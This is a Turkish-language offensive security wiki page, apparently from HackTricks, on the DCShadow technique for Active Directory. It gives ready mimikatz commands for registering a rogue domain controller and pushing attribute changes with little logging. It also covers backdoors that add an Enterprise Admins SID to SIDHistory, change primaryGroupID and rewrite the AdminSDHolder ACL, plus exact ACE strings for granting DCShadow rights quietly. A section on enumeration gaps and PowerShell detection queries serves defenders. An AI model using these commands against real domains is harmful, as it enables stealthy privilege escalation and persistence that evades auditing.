# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

AD'de **yeni bir Etki Alanı Denetleyicisi** kaydeder ve belirli nesnelerde öznitelikleri (SIDHistory, SPN'ler...) **herhangi bir** **günlük** bırakmadan **iletmek** için bunu kullanır; böylece **değişikliklere** ilişkin kayıt oluşmaz. **Kök etki alanı** içinde olmanız ve **DA ayrıcalıklarına** sahip olmanız gerekir.\
Yanlış veri kullanırsanız oldukça çirkin günlüklerin görüneceğini unutmayın.<sup>[[2]](#references)</sup>

Saldırıyı gerçekleştirmek için 2 mimikatz örneğine ihtiyacınız var. Bunlardan biri SYSTEM ayrıcalıklarıyla RPC sunucularını başlatacak (burada yapmak istediğiniz değişiklikleri belirtmeniz gerekir), diğer örnek ise değerleri göndermek için kullanılacak:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

**`elevate::token`** komutunun `mimikatz1` oturumunda çalışmayacağını unutmayın; çünkü bu komut iş parçacığının ayrıcalıklarını yükseltti, ancak bizim **sürecin ayrıcalığını** yükseltmemiz gerekiyor.\
Ayrıca bir "LDAP" nesnesi de seçebilirsiniz: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Değişiklikleri bir DA hesabından veya şu asgari izinlere sahip bir kullanıcıdan gönderebilirsiniz:

- **Etki alanı nesnesinde**:
  - _DS-Install-Replica_ (Etki Alanına çoğaltma ekleme/kaldırma)
  - _DS-Replication-Manage-Topology_ (Çoğaltma topolojisini yönetme)
  - _DS-Replication-Synchronize_ (Çoğaltma eşitlemesi)
- **Sites nesnesinde** (ve alt öğelerinde), **Configuration kapsayıcısında**:
  - _CreateChild ve DeleteChild_
- **DC olarak kayıtlı bilgisayarın** nesnesinde:
  - _WriteProperty_ (Write değil)
- **Hedef nesnede**:
  - _WriteProperty_ (Write değil)

Ayrıcalıksız bir kullanıcıya bu ayrıcalıkları vermek için [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) komutunu kullanabilirsiniz (bunun bazı günlük kayıtları bırakacağını unutmayın). Bu, DA ayrıcalıklarına sahip olmaktan çok daha kısıtlayıcıdır.\
Örneğin: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose`Bu, _**student1**_ kullanıcı adının _**mcorp-student1**_ makinesinde oturum açtığında _**root1user**_ nesnesi üzerinde DCShadow izinlerine sahip olduğu anlamına gelir.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Arka kapılar oluşturmak için DCShadow kullanma

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Birincil grup suistimali, numaralandırma boşlukları ve tespit

- `primaryGroupID`, grup `member` listesinden ayrı bir özniteliktir. DCShadow/DSInternals bu değeri doğrudan yazabilir (ör. **Domain Admins** için `primaryGroupID=512` ayarlamak); bu işlemde makinedeki LSASS denetimi devreye girmez, ancak AD yine de kullanıcıyı **taşır** : PGID'yi değiştirmek, önceki birincil gruptaki üyeliği her zaman kaldırır (hedef grup ne olursa olsun aynı davranış geçerlidir), dolayısıyla eski birincil grup üyeliğini koruyamazsınız.<sup>[[1]](#references)</sup>
- Varsayılan araçlar, kullanıcının mevcut birincil grubundan çıkarılmasını engeller (`ADUC`, `Remove-ADGroupMember`); bu nedenle PGID'yi değiştirmek genellikle doğrudan dizin yazma işlemleri gerektirir (DCShadow/`Set-ADDBPrimaryGroup`).
- Üyelik raporlaması tutarsızdır:
  - **Dahil edenler** : Birincil gruptan türetilen üyeleri gösterir: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Yönetim Merkezi.
  - **Atlayanlar** : Birincil gruptan türetilen üyeleri göstermez: `Get-ADGroup "Domain Admins" -Properties member`, `member` özniteliğini inceleyen ADSI Edit, `Get-ADUser <user> -Properties memberOf`.
- Özyinelemeli denetimler, **birincil grubun kendisi iç içe geçmişse** birincil grup üyelerini atlayabilir (ör. kullanıcının PGID'si, Domain Admins içindeki iç içe geçmiş bir gruba işaret ediyorsa); `Get-ADGroupMember -Recursive` veya LDAP özyinelemeli filtreleri, özyineleme birincil grupları açıkça çözümlemediği sürece bu kullanıcıyı döndürmez.
- DACL hileleri: Saldırganlar, çoğu PowerShell sorgusundan etkin üyeliği gizlemek için kullanıcıdaki `primaryGroupID` özniteliğinde (veya AdminSDHolder tarafından korunmayan gruplarda `member` grup özniteliğinde) **ReadProperty okuma iznini reddedebilir** ; `net group` üyeliği yine de çözümler. AdminSDHolder tarafından korunan gruplar bu tür reddetme izinlerini sıfırlar.

Algılama/izleme örnekleri:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

`primaryGroupID` veya gizli özniteliklerin yol açtığı tutarsızlıkları saptamak için ayrıcalıklı grupları çapraz denetleyin; `Get-ADGroupMember` çıktısını `Get-ADGroup -Properties member` ya da ADSI Edit ile karşılaştırın.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - DCShadow izinlerini DCShadow kullanarak verme (değiştirilmiş izin günlükleri olmadan)

Kullanıcımızın SID'sine sahip aşağıdaki ACE'leri sona eklememiz gerekiyor:<sup>[[2]](#references)</sup>

- Etki alanı nesnesinde:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- Saldırgan bilgisayar nesnesinde: `(A;;WP;;;UserSID)`
- Hedef kullanıcı nesnesinde: `(A;;WP;;;UserSID)`
- Yapılandırma kapsayıcısındaki Sites nesnesinde: `(A;CI;CCDC;;;UserSID)`

Bir nesnenin mevcut ACE'sini almak için: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

Bu durumda tek bir değişiklik değil, **birkaç değişiklik** yapmanız gerekir. **mimikatz1 oturumunda** (RPC sunucusu), her değişiklikte **`/stack` parametresini kullanın**. Ardından, sahte sunucudaki yığılmış tüm değişiklikleri uygulamak için **`/push`** komutunu yalnızca bir kez kullanmanız gerekir.

[**ired.team'de DCShadow hakkında daha fazla bilgi.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [TrustedSec - Birincil Grup Davranışı, Raporlama ve İstismar Üzerine Deneyimler](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [ired.team'de DCShadow incelemesi](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
